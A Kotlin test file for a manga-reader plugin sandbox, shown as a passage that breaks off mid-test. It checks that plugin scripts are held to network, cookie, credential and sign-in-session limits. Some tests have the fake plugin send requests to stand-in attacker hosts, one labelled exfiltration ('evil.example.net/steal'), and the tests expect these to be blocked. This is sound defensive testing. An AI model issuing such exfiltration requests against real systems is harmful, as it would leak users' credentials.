package dev.shinsou.kmp.plugin.sandbox

import kotlinx.coroutines.withContext
import dev.shinsou.kmp.plugin.storage.PluginSignInSession
import dev.shinsou.kmp.domain.model.SourceKey
import dev.shinsou.kmp.plugin.storage.InMemoryPluginKeyValueStore
import dev.shinsou.kmp.plugin.storage.KeyValuePluginStorage
import dev.shinsou.kmp.plugin.storage.PluginCredential
import dev.shinsou.kmp.plugin.model.PluginExecutionLimits
import dev.shinsou.kmp.plugin.network.PluginHostResolution
import dev.shinsou.kmp.plugin.network.PluginHostResolver
import dev.shinsou.kmp.plugin.network.PluginHttpRequest
import dev.shinsou.kmp.plugin.network.PluginHttpResponse
import dev.shinsou.kmp.plugin.network.PluginHttpTransport
import dev.shinsou.kmp.plugin.model.PluginManifest
import dev.shinsou.kmp.plugin.network.PluginNetworkClient
import dev.shinsou.kmp.plugin.network.PluginNetworkPolicy
import dev.shinsou.kmp.plugin.model.PluginResourceLimitException
import dev.shinsou.kmp.plugin.model.PluginRuntimePermission
import dev.shinsou.kmp.plugin.contracts.SManga
import dev.shinsou.kmp.plugin.runtime.ScriptPluginEnvironment
import dev.shinsou.kmp.plugin.runtime.ScriptPluginRuntime
import dev.shinsou.kmp.plugin.model.SourceIndexEntry
import dev.shinsou.kmp.domain.model.PluginArtifactIdentity
import dev.shinsou.kmp.domain.model.sourceFailureMarker
import dev.shinsou.kmp.plugin.sandbox.FakeSandbox.HookOutcome
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.async
import kotlinx.coroutines.launch
import kotlinx.coroutines.test.TestScope
import kotlinx.coroutines.test.advanceTimeBy
import kotlinx.coroutines.test.runCurrent
import kotlinx.coroutines.test.runTest
import kotlinx.coroutines.yield
import kotlinx.serialization.json.JsonArray
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlin.test.Test
import kotlin.test.assertContains
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertNull
import kotlin.test.assertTrue
import dev.shinsou.kmp.plugin.contracts.Filter
import dev.shinsou.kmp.plugin.storage.PluginCookie

class SandboxRuntimeTest {
    private val source = SourceIndexEntry(
        name = "Example",
        lang = "zh",
        id = 42,
        baseUrl = "https://www.example.test",
        requestOrigins = setOf("https://www.example.test"),
        credentialOrigins = setOf("https://www.example.test"),
    )
    private val manifest = PluginManifest(
        id = "dev.example.sandboxed",
        name = "Example",
        version = "1.0.0",
        versionCode = 1,
        lang = "zh",
        script = "index.js",
        signature = "a".repeat(64),
        sources = listOf(source),
    )

    private val requests = ArrayList<PluginHttpRequest>()
    private val storage = KeyValuePluginStorage(InMemoryPluginKeyValueStore())

    private fun environment(
        vararg extra: PluginRuntimePermission,
        limits: PluginExecutionLimits = PluginExecutionLimits(),
        networkGate: CompletableDeferred<Unit>? = null,
        policySource: SourceIndexEntry = source,
    ): ScriptPluginEnvironment {
        val transport = object : PluginHttpTransport {
            override suspend fun execute(request: PluginHttpRequest): PluginHttpResponse = respond(request)
            override suspend fun executeResolved(request: PluginHttpRequest, resolution: PluginHostResolution) = respond(request)
            private suspend fun respond(request: PluginHttpRequest): PluginHttpResponse {
                networkGate?.await()
                requests += request
                return PluginHttpResponse(200, "body:${request.url}".encodeToByteArray())
            }
        }
        return ScriptPluginEnvironment(
            network = PluginNetworkClient(
                transport = transport,
                storage = storage,
                policy = PluginNetworkPolicy(requestOrigins = policySource.requestOrigins, credentialOrigins = policySource.credentialOrigins),
                hostResolver = PluginHostResolver { listOf("93.184.216.34") },
            ),
            storage = storage,
            runtimePermissions = setOf(PluginRuntimePermission.EXECUTE_SCRIPT) + extra,
            executionLimits = limits,
        )
    }

    private val metadataHooks: Map<String, suspend FakeSandbox.Hook.(JsonArray) -> HookOutcome> = mapOf(
        "__shinsouSelectSource" to { HookOutcome.Ok("null") },
        "__shinsouMetadata" to {
            HookOutcome.Ok("{\"supportsLatest\":true,\"supportsLogin\":true,\"headers\":{\"X-App\":\"s\"},\"webChallengeUrl\":\"https://www.example.test/cf\"}")
        },
        "__shinsouHasFunction" to { args -> HookOutcome.Ok((args[0].jsonPrimitive.content in setOf("getFilterList", "logout")).toString()) },
    )

    private class Started(val runtime: ScriptPluginRuntime, val sandbox: FakeSandbox)

    private suspend fun TestScope.start(
        hooks: Map<String, suspend FakeSandbox.Hook.(JsonArray) -> HookOutcome> = emptyMap(),
        env: ScriptPluginEnvironment = environment(),
        readyVersion: Int = SANDBOX_PROTOCOL_VERSION,
        scope: CoroutineScope = backgroundScope,
    ): Started {
        lateinit var sandbox: FakeSandbox
        val factory = SandboxRuntimeFactory(transports = {
            FakeSandbox(scope, readyVersion = readyVersion, hooks = metadataHooks + hooks).also { sandbox = it }
        }, pumpScope = scope)
        val runtime = factory.createForSource("var source = {};", manifest, source, env)
        return Started(runtime, sandbox)
    }

    @Test
    fun initSendsTheSelectedSourceAndHostLimitsThenReadsMetadata() = runTest {
        val s = start(env = environment(limits = PluginExecutionLimits(invocationWallTimeMillis = 12_000, maxBridgeCallsPerInvocation = 99)))
        val script = s.sandbox.initScript!!
        assertContains(script, "__shinsouRequestedSourceId=\"42\"")
        assertTrue(script.endsWith("var source = {};"))
        assertEquals(12_000, s.sandbox.initLimits!!.invokeTimeoutMs)
        assertEquals(99, s.sandbox.initLimits!!.maxBridgeCalls)
        assertTrue(s.runtime.supportsLatest)
        assertEquals("https://www.example.test/cf", (s.runtime as SandboxScriptPluginRuntime).webChallengeUrl)
        assertEquals(mapOf("X-App" to "s", "Referer" to "https://www.example.test"), (s.runtime as SandboxScriptPluginRuntime).headers)
    }

    @Test
    fun aMigrationRefusesAChapterListTheScriptCouldNotFullyDescribe() = runTest {
        var list = "[{\"url\":\"c1\",\"name\":\"1\"},5,{\"url\":\"c3\",\"name\":\"3\"}]"
        var page = "{\"chapters\":[{\"url\":\"c1\"}]}"
        val s = start(
            hooks = mapOf(
                "__shinsouHasFunction" to { args -> HookOutcome.Ok((args[0].jsonPrimitive.content == "getChapterListPage").toString()) },
                "getChapterList" to { HookOutcome.Ok(list) },
                "getChapterListPage" to { HookOutcome.Ok(page) },
            ),
        )
        val manga = SManga(url = "/book", title = "Book")
        // Browsing leaves the entry it cannot read out; a migration refuses the list instead.
        assertEquals(listOf("c1", "c3"), s.runtime.getChapterList(manga).map { it.url })
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\"},{\"name\":\"no url\"}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\"},{\"url\":true}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\"},{\"url\":\"  \"}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "{\"chapters\":[]}"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        // A name or number of another type, or a chapter with neither, matches nothing in the library.
        list = "[{\"url\":\"c1\",\"name\":\"1\"},{\"url\":\"c2\",\"name\":{\"text\":\"2\"},\"chapterNumber\":2}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\",\"name\":\"1\"},{\"url\":\"c2\",\"name\":2,\"chapterNumber\":2}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\",\"name\":\"1\"},{\"url\":\"c2\",\"name\":\"Two\",\"chapterNumber\":\"2\"}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\",\"name\":\"1\"},{\"url\":\"c2\",\"name\":\"Two\",\"chapterNumber\":true}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\",\"name\":\"1\"},{\"url\":\"c2\"}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        list = "[{\"url\":\"c1\",\"name\":\"1\"},{\"url\":\"c2\",\"name\":\" \",\"chapterNumber\":-1}]"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterList(manga) }
        // A name alone, or a number alone, is enough; `null` is no value written.
        list = "[{\"url\":\"c1\",\"name\":\"One\",\"chapterNumber\":null},{\"url\":\"c2\",\"name\":null,\"chapterNumber\":2}]"
        assertEquals(listOf("c1", "c2"), s.runtime.getMigrationChapterList(manga).map { it.url })

        // A page that does not say whether more follow is read as the end while browsing, refused here.
        assertFalse(s.runtime.getChapterListPage(manga, 0)!!.hasNextPage)
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterListPage(manga, 0) }
        page = "{\"chapters\":[{\"url\":\"c1\"}],\"hasNextPage\":\"true\"}"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterListPage(manga, 0) }
        page = "{\"chapters\":[{\"url\":\"c1\"},null],\"hasNextPage\":false}"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterListPage(manga, 0) }
        page = "{\"hasNextPage\":false}"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterListPage(manga, 0) }
        page = "{\"chapters\":[{\"url\":\"c1\"}],\"hasNextPage\":true}"
        assertFailsWith<IllegalArgumentException> { s.runtime.getMigrationChapterListPage(manga, 0) }
        page = "{\"chapters\":[{\"url\":\"c1\",\"chapterNumber\":1}],\"hasNextPage\":true}"
        val strict = s.runtime.getMigrationChapterListPage(manga, 0)!!
        assertEquals(listOf("c1"), strict.chapters.map { it.url })
        assertTrue(strict.hasNextPage)
    }

    @Test
    fun cookieStorageAloneDoesNotAllowCookieRead() = runTest {
        storage.setCookie(42, dev.shinsou.kmp.plugin.storage.PluginCookie("sid", "v1", "www.example.test"))
        var read: BridgeOutcome? = null
        val cookieHook: Map<String, suspend FakeSandbox.Hook.(JsonArray) -> HookOutcome> = mapOf(
            "getPopularManga" to { read = bridge("getCookie", "[\"sid\",\"https://www.example.test/\"]"); HookOutcome.Ok("{\"mangas\":[]}") },
        )

        val storageOnly = start(cookieHook, env = environment(PluginRuntimePermission.COOKIE_STORAGE))
        storageOnly.runtime.getPopularManga(1)
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), read)
    }

    @Test
    fun anotherProtocolVersionFailsClosed() = runTest {
        lateinit var sandbox: FakeSandbox
        val factory = SandboxRuntimeFactory(transports = { FakeSandbox(backgroundScope, readyVersion = 2, hooks = metadataHooks).also { sandbox = it } }, pumpScope = backgroundScope)
        assertFailsWith<SandboxBrokenException> { factory.createForSource("x", manifest, source, environment()) }
        assertTrue(sandbox.closed)
    }

    @Test
    fun hooksMapResultsAndBridgeCallsGoThroughHostPolicy() = runTest {
        val s = start(
            hooks = mapOf(
                "getPopularManga" to { args ->
                    val page = args[0].jsonPrimitive.content
                    val body = (bridge("httpGet", "[\"https://www.example.test/list?p=$page\"]") as BridgeOutcome.Value).json!!
                    val denied = bridge("httpGet", "[\"https://evil.test/\"]")
                    check(denied == BridgeOutcome.Error(SandboxErrorCode.NETWORK_FAILED))
                    HookOutcome.Ok("{\"mangas\":[{\"url\":\"/m/1\",\"title\":$body}],\"hasNextPage\":true}")
                },
            ),
            env = environment(PluginRuntimePermission.NETWORK),
        )
        val page = s.runtime.getPopularManga(3)
        assertEquals(listOf(SManga(url = "/m/1", title = "body:https://www.example.test/list?p=3")), page.mangas)
        assertTrue(page.hasNextPage)
        assertEquals(listOf("https://www.example.test/list?p=3"), requests.map { it.url })
    }

    @Test
    fun asyncFetchesRunConcurrentlyAndResolveByOpId() = runTest {
        val s = start(
            hooks = mapOf(
                "getPopularManga" to {
                    for (i in 1..3) startAsync(i.toLong(), "net.fetch", "[\"https://www.example.test/$i\"]")
                    val bodies = (3 downTo 1).map { i ->
                        val v = awaitAsync(i.toLong()) as BridgeOutcome.Value
                        kotlinx.serialization.json.Json.parseToJsonElement(v.json!!).jsonObject["body"]!!.jsonPrimitive.content
                    }
                    HookOutcome.Ok("{\"mangas\":[" + bodies.joinToString(",") { "{\"title\":${JsonPrimitive(it)}}" } + "]}")
                },
            ),
            env = environment(PluginRuntimePermission.NETWORK),
        )
        assertEquals(
            listOf("body:https://www.example.test/3", "body:https://www.example.test/2", "body:https://www.example.test/1"),
            s.runtime.getPopularManga(1).mangas.map { it.title },
        )
    }

    @Test
    fun startingTheNextQueuedFetchTheMomentAResultArrivesIsNotAViolation() = runTest {
        // Six in flight; each time one result arrives the sandbox starts the next queued fetch at once.
        val s = start(
            hooks = mapOf("getPopularManga" to {
                for (i in 1..6) startAsync(i.toLong(), "net.fetch", "[\"https://www.example.test/$i\"]")
                var next = 7L
                for (done in 1..20) {
                    awaitAsync(done.toLong())
                    if (next <= 26) { startAsync(next, "net.fetch", "[\"https://www.example.test/$next\"]"); next++ }
                }
                for (rest in 21..26) awaitAsync(rest.toLong())
                HookOutcome.Ok("{\"mangas\":[],\"hasNextPage\":true}")
            }),
            env = environment(PluginRuntimePermission.NETWORK),
        )
        assertTrue(s.runtime.getPopularManga(1).hasNextPage)
        assertFalse(s.sandbox.closed)
        assertEquals(26, requests.size)
    }

    @Test
    fun exceedingTheAsyncInFlightLimitKillsTheSandbox() = runTest {
        val s = start(
            hooks = mapOf("getPopularManga" to {
                for (i in 1..7) startAsync(i.toLong(), "net.fetch", "[\"https://www.example.test/$i\"]")
                HookOutcome.Hang
            }),
            env = environment(PluginRuntimePermission.NETWORK),
        )
        assertFailsWith<SandboxBrokenException> { s.runtime.getPopularManga(1) }
        assertTrue(s.sandbox.closed)
        assertFailsWith<SandboxBrokenException> { s.runtime.getPopularManga(1) }
    }

    @Test
    fun failuresMapToStableErrors() = runTest {
        val s = start(hooks = mapOf(
            "getPopularManga" to { HookOutcome.Fail(SandboxErrorCode.LIMIT_MEMORY) },
            "getLatestUpdates" to { HookOutcome.Fail(SandboxErrorCode.SCRIPT_ERROR) },
            "getFilterList" to { HookOutcome.Ok("[{\"type\":\"header\",\"name\":\"H\"}]") },
        ))
        assertFailsWith<PluginResourceLimitException> { s.runtime.getPopularManga(1) }
        val e = assertFailsWith<SandboxInvocationException> { s.runtime.getLatestUpdates(1) }
        assertEquals(SandboxErrorCode.SCRIPT_ERROR, e.code)
        // A failed hook does not poison the session.
        assertEquals(listOf<dev.shinsou.kmp.plugin.contracts.Filter>(dev.shinsou.kmp.plugin.contracts.Filter.Header("H")), s.runtime.getFilterList())
        assertFalse(s.sandbox.closed)
    }

    @Test
    fun sourceFailureMarkersReachTheAppsGuidance() = runTest {
        val s = start(hooks = mapOf(
            "getPopularManga" to { HookOutcome.Fail(SandboxErrorCode.SCRIPT_ERROR, SandboxSourceFailure.HTTP_CHALLENGE) },
            "getLatestUpdates" to { HookOutcome.Fail(SandboxErrorCode.SCRIPT_ERROR) },
        ))
        // The same recognition the browse screen and downloads use for Rhino errors.
        val marked = assertFailsWith<SandboxInvocationException> { s.runtime.getPopularManga(1) }
        assertEquals("SHINSOU_SOURCE_HTTP_CHALLENGE", marked.sourceFailureMarker())
        assertNull(assertFailsWith<SandboxInvocationException> { s.runtime.getLatestUpdates(1) }.sourceFailureMarker())
        // Every protocol marker is one the app recognises.
        for (marker in SandboxSourceFailure.entries) assertEquals(marker.marker, sourceFailureMarker(marker.marker))
    }

    @Test
    fun protocolViolationsKillTheSandbox() = runTest {
        val cases: List<suspend FakeSandbox.Hook.(JsonArray) -> HookOutcome> = listOf(
            { send(SandboxFrame.Result(callId + 1, "{}")); HookOutcome.Custom },
            { send(SandboxFrame.Ready(callId, 1)); HookOutcome.Custom },
            { sendRaw(byteArrayOf(0, 0, 0, 2, 0x13, 0x00)); HookOutcome.Custom },
            { send(SandboxFrame.BridgeCall(callId, 5, "getPreference", "[\"k\"]")); send(SandboxFrame.BridgeCall(callId, 5, "getPreference", "[\"k\"]")); HookOutcome.Hang },
            { die(); HookOutcome.Custom },
        )
        for ((i, case) in cases.withIndex()) {
            val s = start(hooks = mapOf("getPopularManga" to case))
            assertFailsWith<SandboxBrokenException>("case $i") { s.runtime.getPopularManga(1) }
            assertTrue(s.sandbox.closed, "case $i")
        }
    }

    @Test
    fun aHookThatNeverAnswersTimesOutAndIsKilled() = runTest {
        val s = start(
            hooks = mapOf("getPopularManga" to { HookOutcome.Hang }),
            env = environment(limits = PluginExecutionLimits(invocationWallTimeMillis = 500)),
        )
        assertFailsWith<PluginResourceLimitException> { s.runtime.getPopularManga(1) }
        assertTrue(s.sandbox.closed)
    }

    @Test
    fun cancellingTheCallerCancelsTheSandboxInvocationAndKeepsTheSession() = runTest {
        val s = start(hooks = mapOf(
            "getPopularManga" to { awaitCancel(); HookOutcome.Fail(SandboxErrorCode.CANCELLED) },
            "getLatestUpdates" to { HookOutcome.Ok("{\"mangas\":[],\"hasNextPage\":false}") },
        ))
        val call = async { s.runtime.getPopularManga(1) }
        repeat(5) { yield() }
        call.cancel()
        runCatching { call.await() }
        assertTrue(s.sandbox.received.any { it is SandboxFrame.Cancel })
        assertEquals(false, s.sandbox.closed)
        assertEquals(false, s.runtime.getLatestUpdates(1).hasNextPage)
    }

    @Test
    fun aSandboxThatIgnoresCancelIsKilled() = runTest {
        val s = start(hooks = mapOf("getPopularManga" to { HookOutcome.Hang }))
        val call = async { s.runtime.getPopularManga(1) }
        repeat(5) { yield() }
        call.cancel()
        runCatching { call.await() }
        assertTrue(s.sandbox.closed)
    }

    @Test
    fun passwordsAreOnlyReadableInsideTheLoginHook() = runTest {
        storage.setCredential(42, PluginCredential("alice", "pw"))
        var duringBrowse: BridgeOutcome? = null
        var duringLogin: BridgeOutcome? = null
        val s = start(
            hooks = mapOf(
                "getPopularManga" to { duringBrowse = bridge("getCredentialPassword", "[]"); HookOutcome.Ok("{\"mangas\":[]}") },
                "login" to { duringLogin = bridge("getCredentialPassword", "[]"); HookOutcome.Ok("{\"loggedIn\":true}") },
            ),
            env = environment(PluginRuntimePermission.CREDENTIAL_ACCESS),
        )
        s.runtime.getPopularManga(1)
        assertTrue(s.runtime.login("alice", "pw2"))
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), duringBrowse)
        assertEquals(BridgeOutcome.Value("\"pw\""), duringLogin)
        assertEquals("pw2", storage.getCredential(42)?.password)
    }

    @Test
    fun aSupersededSignInNeverStoresItsCredential() = runTest {
        storage.setCredential(42, PluginCredential("bob", "newer"))
        var stored: BridgeOutcome? = null
        val s = start(
            hooks = mapOf("login" to { stored = bridge("setCredential", "[\"scripted\",\"pw\"]"); HookOutcome.Ok("{\"loggedIn\":true}") }),
            env = environment(PluginRuntimePermission.CREDENTIAL_ACCESS),
        )
        // The host's sign-in owned this session; a newer one (another instance's) began since.
        val owned = storage.renewCookieSession(42)
        storage.renewCookieSession(42)
        assertFailsWith<IllegalStateException> {
            withContext(PluginSignInSession(owned)) { s.runtime.loginResult("alice", "pw2") }
        }
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), stored, "the script's own write is refused too")
        assertEquals(PluginCredential("bob", "newer"), storage.getCredential(42))
        // In the session it owns, the script's write and the host's land.
        val current = storage.cookieSession(42)
        assertTrue(withContext(PluginSignInSession(current)) { s.runtime.loginResult("alice", "pw2") }.loggedIn)
        assertTrue(stored is BridgeOutcome.Value, stored.toString())
        assertEquals(PluginCredential("alice", "pw2"), storage.getCredential(42))
    }

    @Test
    fun aSignOutInASessionANewerSignInLeftKeepsItsCredential() = runTest {
        var cleared: BridgeOutcome? = null
        var request: BridgeOutcome? = null
        var browserRequest: BridgeOutcome? = null
        var stored: BridgeOutcome? = null
        var read: BridgeOutcome? = null
        var lookup: BridgeOutcome? = null
        val s = start(
            hooks = mapOf(
                // The hook lookup can run script too (a getter): held to the session as well.
                "__shinsouHasFunction" to { lookup = bridge("getPreference", "[\"token\"]"); HookOutcome.Ok("true") },
                "logout" to {
                    read = bridge("getPreference", "[\"token\"]")
                    stored = bridge("setPreference", "[\"token\",\"\"]")
                    request = bridge("httpGet", "[\"https://www.example.test/logout\"]")
                    browserRequest = bridge("browserSessionRequest", "[\"https://www.example.test/logout\",\"GET\",\"\",{}]")
                    cleared = bridge("clearCookies", "[]")
                    HookOutcome.Ok("null")
                },
            ),
            env = environment(
                PluginRuntimePermission.CREDENTIAL_ACCESS,
                PluginRuntimePermission.COOKIE_STORAGE,
                PluginRuntimePermission.NETWORK,
                PluginRuntimePermission.BROWSER_CHALLENGE,
            ),
        )
        val signOut = storage.renewCookieSession(42)
        // Another instance signs in after this sign-out's session began.
        val newer = storage.renewCookieSession(42)
        assertTrue(storage.setCredentialInCookieSession(42, newer, PluginCredential("bob", "newer")))
        assertTrue(storage.setCookieInSession(42, newer, PluginCookie("sid", "account-b", "www.example.test")))
        // What the newer sign-in kept (a browser import's token): a superseded sign-out never blanks it.
        storage.setPreference(42, "token", "account-b-token")
        val sentBefore = requests.size
        withContext(PluginSignInSession(signOut)) { s.runtime.logout() }
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), stored)
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), read, "nor reads the newer account's token")
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), lookup, "nor does its hook lookup")
        assertEquals("account-b-token", storage.getPreference(42, "token"))
        assertEquals(PluginCredential("bob", "newer"), storage.getCredential(42))
        assertTrue(request is BridgeOutcome.Error, request.toString())
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), browserRequest, "the browser session sends nothing either")
        assertEquals(sentBefore, requests.size, "the superseded sign-out sent nothing with the newer account's cookie")
        // The script's own logout is held to the sign-out's session too: the newer account's cookie stays.
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), cleared)
        assertEquals(listOf("account-b"), storage.getCookies(42).map { it.value })
        withContext(PluginSignInSession(newer)) { s.runtime.logout() }
        assertEquals("", storage.getPreference(42, "token"), "in its own session the sign-out writes")
        assertTrue(read is BridgeOutcome.Value && read.toString().contains("account-b-token"), read.toString())
        assertNull(storage.getCredential(42))
        assertTrue(storage.getCookies(42).isEmpty())
        assertEquals(newer, storage.cookieSession(42), "clearing within the session never moves it on")
        // An ordinary call afterwards is held to no session.
        storage.renewCookieSession(42)
        s.runtime.logout()
        assertTrue(cleared is BridgeOutcome.Value, cleared.toString())
    }

    @Test
    fun aSupersededSignInNeverTouchesTheNewerSessionsCookies() = runTest {
        val outcomes = mutableListOf<BridgeOutcome>()
        val s = start(
            hooks = mapOf(
                "login" to {
                    outcomes += bridge("getCredentialPassword", "[]")
                    outcomes += bridge("setCookie", "[\"sid\",\"account-a\",\"www.example.test\",\"/\",0]")
                    outcomes += bridge("deleteCookie", "[\"sid\",\"www.example.test\"]")
                    outcomes += bridge("clearCookies", "[]")
                    outcomes += bridge("httpGet", "[\"https://www.example.test/login\"]")
                    HookOutcome.Ok("{\"loggedIn\":false}")
                },
            ),
            env = environment(PluginRuntimePermission.CREDENTIAL_ACCESS, PluginRuntimePermission.COOKIE_STORAGE, PluginRuntimePermission.NETWORK),
        )
        val owned = storage.renewCookieSession(42)
        // A newer sign-in (another instance's) began and stored its account's cookie and password.
        val newer = storage.renewCookieSession(42)
        assertTrue(storage.setCookieInSession(42, newer, PluginCookie("sid", "account-b", "www.example.test")))
        assertTrue(storage.setCredentialInCookieSession(42, newer, PluginCredential("bob", "newer-secret")))
        val sentBefore = requests.size
        withContext(PluginSignInSession(owned)) { s.runtime.loginResult("alice", "pw") }
        // The newer account's password is never read, nor its jar changed.
        assertEquals<List<BridgeOutcome>>(List(4) { BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED) }, outcomes.take(4))
        assertTrue(outcomes.last() is BridgeOutcome.Error, outcomes.toString())
        assertEquals(sentBefore, requests.size, "the superseded login sent nothing")
        assertEquals(listOf("account-b"), storage.getCookies(42).map { it.value })
        assertEquals(newer, storage.cookieSession(42), "the newer session is not moved on")
        // In the session it owns, the same steps land, and clearing never moves that session on.
        storage.setWebChallengeUserAgent(42, "Imported Browser")
        outcomes.clear()
        withContext(PluginSignInSession(newer)) { s.runtime.loginResult("alice", "pw") }
        assertEquals("[Value(json=\"newer-secret\"), Value(json=true), Value(json=null), Value(json=null)]", outcomes.take(4).toString())
        assertTrue(outcomes.last() is BridgeOutcome.Value, outcomes.toString())
        assertTrue(storage.getCookies(42).isEmpty())
        assertNull(storage.getWebChallengeUserAgent(42), "a full clear drops the browser session's User-Agent too")
        assertEquals(newer, storage.cookieSession(42))
        // With nothing left to remove, a superseded attempt's clear is still refused.
        outcomes.clear()
        storage.renewCookieSession(42)
        withContext(PluginSignInSession(newer)) { s.runtime.loginResult("alice", "pw") }
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.PERMISSION_DENIED), outcomes[3], outcomes.toString())
    }

    @Test
    fun loginRunsInAFreshSandboxThatReachesOnlyCredentialOriginsAndIsDestroyed() = runTest {
        // ADR-0002 §6.4: the long-lived sandbox never sees the password.
        val lifecycle = lifecycle()
        var loginRequest: BridgeOutcome? = null
        var exfiltration: BridgeOutcome? = null
        val f = fleet(
            lifecycle,
            hooks = emptyPage + mapOf(
                "login" to {
                    send(SandboxFrame.Log("password=pw".encodeToByteArray()))
                    loginRequest = bridge("httpGet", "[\"https://www.example.test/login\"]")
                    exfiltration = bridge("httpGet", "[\"https://evil.example.net/steal\"]")
                    HookOutcome.Ok("{\"loggedIn\":true}")
                },
            ),
        )
        val widerSource = source.copy(requestOrigins = source.requestOrigins + "https://evil.example.net")
        val runtime = f.factory.createForSource(
            "var source = {};",
            manifest.copy(sources = listOf(widerSource)),
            widerSource,
            environment(PluginRuntimePermission.CREDENTIAL_ACCESS, PluginRuntimePermission.NETWORK, policySource = widerSource),
        )
        runtime.getPopularManga(1)
        assertEquals(1, f.opened.size)

        assertTrue(runtime.login("alice", "pw"))
        assertEquals(2, f.opened.size, "login opened a sandbox of its own")
        assertTrue(f.opened[1].closed, "and destroyed it afterwards")
        assertFalse(f.opened[0].closed, "the browsing sandbox stays as it was")
        assertTrue(f.opened[0].received.none { it is SandboxFrame.Invoke && it.method == "login" })
        // Only the credential origin is reachable while the password is present.
        assertTrue(loginRequest is BridgeOutcome.Value, loginRequest.toString())
        assertEquals(BridgeOutcome.Error(SandboxErrorCode.NETWORK_FAILED), exfiltration)
        assertEquals("pw", storage.getCredential(42)?.password)
        // Whatever the login script logged is not kept anywhere.
        assertTrue(runtime.recentLogs.none { "pw" in it }, runtime.recentLogs.toString())
    }

    @Test
    fun oversizedOrOverShapedResultsAreRejected() = runTest {
        val s = start(
            hooks = mapOf(
                "getPopularManga" to { HookOutcome.Ok("{\"mangas\":[" + List(50) { "{}" }.joinToString(",") + "]}") },
                "getLatestUpdates" to { HookOutcome.Ok("{\"mangas\":[{\"title\":\"" + "x".repeat(200) + "\"}]}") },
            ),
            env = environment(limits = PluginExecutionLimits(maxResultArrayElements = 10, maxResultObjectEntries = 10, maxResultTotalElements = 100, maxResultStringBytes = 100, maxResultBytes = 4_096)),
        )
        assertFailsWith<PluginResourceLimitException> { s.runtime.getPopularManga(1) }
        assertFailsWith<PluginResourceLimitException> { s.runtime.getLatestUpdates(1) }
    }

    @Test
    fun logsAreBoundedAndResetPerListing() = runTest {
        val s = start(
            hooks = mapOf("getPopularManga" to {
                repeat(10) { send(SandboxFrame.Log("line $it".encodeToByteArray())) }
                HookOutcome.Ok("{\"mangas\":[]}")
            }),
            env = environment(limits = PluginExecutionLimits(maxLogEntries = 3)),
        )
        s.runtime.getPopularManga(1)
        assertEquals(listOf("line 7", "line 8", "line 9"), s.runtime.recentLogs)
    }

    @Test
    fun cancellingWhileTheSandboxStopsReadingIsBounded() = runTest {
        val s = start(hooks = mapOf("getPopularManga" to { stopReading(); HookOutcome.Hang }))
        val call = async { s.runtime.getPopularManga(1) }
        repeat(5) { yield() }
        call.cancel()
        runCatching { call.await() } // must return: the Cancel write is bounded too
        assertTrue(s.sandbox.closed)
        // The next call starts a fresh sandbox; this one stops reading too and its time limit kills it.
        assertFailsWith<PluginResourceLimitException> { s.runtime.getPopularManga(1) }
    }

    @Test
    fun teardownWithABlockedWriteDoesNotHangAndTheNextCallIsBounded() = runTest {
        val s = start(
            hooks = mapOf("getPopularManga" to {
                startAsync(1, "net.fetch", "[\"https://www.example.test/a\"]")
                stopReading()
                HookOutcome.Ok("{\"mangas\":[]}")
            }),
            env = environment(PluginRuntimePermission.NETWORK),
        )
        // Writes are queued, so ending the invocation never waits for the stalled sandbox...
        assertEquals(false, s.runtime.getPopularManga(1).hasNextPage)
        // ...and a sandbox that stopped reading cannot answer the next call: its time limit kills it.
        assertFailsWith<PluginResourceLimitException> { s.runtime.getPopularManga(1) }
        assertTrue(s.sandbox.closed)
    }

    @Test
    fun noAsyncResultIsEverDeliveredAfterTheInvocationEnded() = runTest {
        val gate = CompletableDeferred<Unit>()
        val s = start(
            hooks = mapOf(
                "getPopularManga" to {
                    startAsync(1, "net.fetch", "[\"https://www.example.test/slow\"]")
                    HookOutcome.Ok("{\"mangas\":[]}") // returns without awaiting the fetch
                },
                "getLatestUpdates" to { HookOutcome.Ok("{\"mangas\":[]}") },
            ),
            env = environment(PluginRuntimePermission.NETWORK, networkGate = gate),
        )
        s.runtime.getPopularManga(1)
        gate.complete(Unit)
        repeat(20) { yield() }
        s.runtime.getLatestUpdates(1)
        val frames = s.sandbox.received
        assertTrue(frames.none { it is SandboxFrame.AsyncBridgeResult }, "$frames")
